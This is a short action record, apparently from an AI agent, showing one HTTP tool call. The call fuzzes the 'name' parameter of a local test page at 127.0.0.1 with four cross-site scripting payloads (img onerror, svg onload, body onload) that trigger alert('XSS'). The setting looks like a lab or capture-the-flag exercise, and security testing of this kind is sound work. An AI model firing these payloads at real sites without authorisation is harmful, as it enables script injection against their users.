# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-requests":4,"query":{"name":"{{params(payload)}}"},"url":"http://127.0.0.1:32814/page","variables":{"payload":["\u003cimg src=x onerror=alert('XSS')\u003e","\u003csvg onload=alert('XSS')\u003e","\u003cbody onload=alert('XSS')\u003e","\u003cimg src=x onerror=alert(`XSS`)\u003e"]},"verbose":false},"identifier":"xss_payloads"}
```

